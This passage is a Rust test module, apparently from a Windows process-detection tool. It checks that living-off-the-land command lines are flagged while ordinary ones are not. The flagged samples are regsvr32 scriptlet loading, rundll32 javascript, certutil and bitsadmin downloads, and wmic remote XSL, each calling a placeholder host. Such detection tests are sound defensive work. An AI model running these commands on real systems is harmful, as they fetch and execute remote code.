                r"regsvr32 /s /n /u /i:http://a.example/x.sct scrobj.dll",
                flags::REGSVR32_SCRIPT,
            ),
            (
                "regsvr32.exe",
                r#"regsvr32 -i:"\\server\x.sct" scrobj.dll"#,
                flags::REGSVR32_SCRIPT,
            ),
            (
                "rundll32.exe",
                r#"rundll32 javascript:"\..\mshtml,RunHTMLApplication""#,
                flags::RUNDLL32_SCRIPT,
            ),
            (
                "certutil.exe",
                r"certutil -urlcache -split -f http://a.example/x x.exe",
                flags::CERTUTIL_DOWNLOAD,
            ),
            (
                "bitsadmin.exe",
                r"bitsadmin /Transfer job https://a.example/x C:\x.exe",
                flags::BITSADMIN_DOWNLOAD,
            ),
            (
                "wmic.exe",
                r#"wmic os get /format:"https://a.example/x.xsl""#,
                flags::WMIC_SCRIPT,
            ),
        ] {
            assert_eq!(command(name, cmdline), [flag], "{cmdline}");
        }
    }

    #[test]
    fn normal_commands_are_not_flagged() {
        for (name, cmdline) in [
            ("powershell.exe", ""),
            ("powershell.exe", "-"),
            ("powershell.exe", "powershell -"),
            (
                "powershell.exe",
                r"powershell -ExecutionPolicy RemoteSigned -File C:\x.ps1",
            ),
            (
                "powershell.exe",
                r"powershell -ep bypass -File x.ps1 -e ZABpAHIA",
            ),
            ("powershell.exe", r"powershell C:\x.ps1 -enc ZABpAHIA"),
            ("powershell.exe", r"powershell -Command tool -e ZABpAHIA"),
            ("powershell.exe", r"powershell -enc"),
            ("powershell.exe", r"powershell -enc C:\x.txt"),
            (
                "powershell.exe",
                r"powershell Invoke-WebRequest https://a.example/x -OutFile x",
            ),
            ("powershell.exe", r"powershell iex $code"),
            ("powershell.exe", r"powershell C:\iexplore\curl.ps1"),
            ("mshta.exe", r"mshta C:\setup\start.hta"),
            ("regsvr32.exe", r"regsvr32 /s /i:user C:\x.dll"),
            (
                "rundll32.exe",
                r"rundll32 url.dll,FileProtocolHandler https://a.example",
            ),
            ("certutil.exe", r"certutil -hashfile x SHA256"),
            ("certutil.exe", r"certutil -urlcache * delete"),
            ("bitsadmin.exe", r"bitsadmin /list"),
            ("wmic.exe", r"wmic os get /format:list"),
            (
                "notepad.exe",
                r"notepad mshta https://a.example -enc ZABpAHIA",
            ),
        ] {
            assert_eq!(command(name, cmdline), Vec::<String>::new(), "{cmdline}");
        }
    }

    #[test]
    fn normal_details_are_not_flagged() {
        let normal = ProcessData {
            ppid_name: "services.exe".to_string(),
            ppath: "C:\\Windows\\System32\\svchost.exe".to_string(),
            puser: "NT AUTHORITY\\SYSTEM".to_string(),
            cmdline: "C:\\Windows\\system32\\svchost.exe -k netsvcs".to_string(),
            ..process("svchost.exe")
        };
        assert_eq!(check_process(&normal), Vec::<String>::new());
    }
}
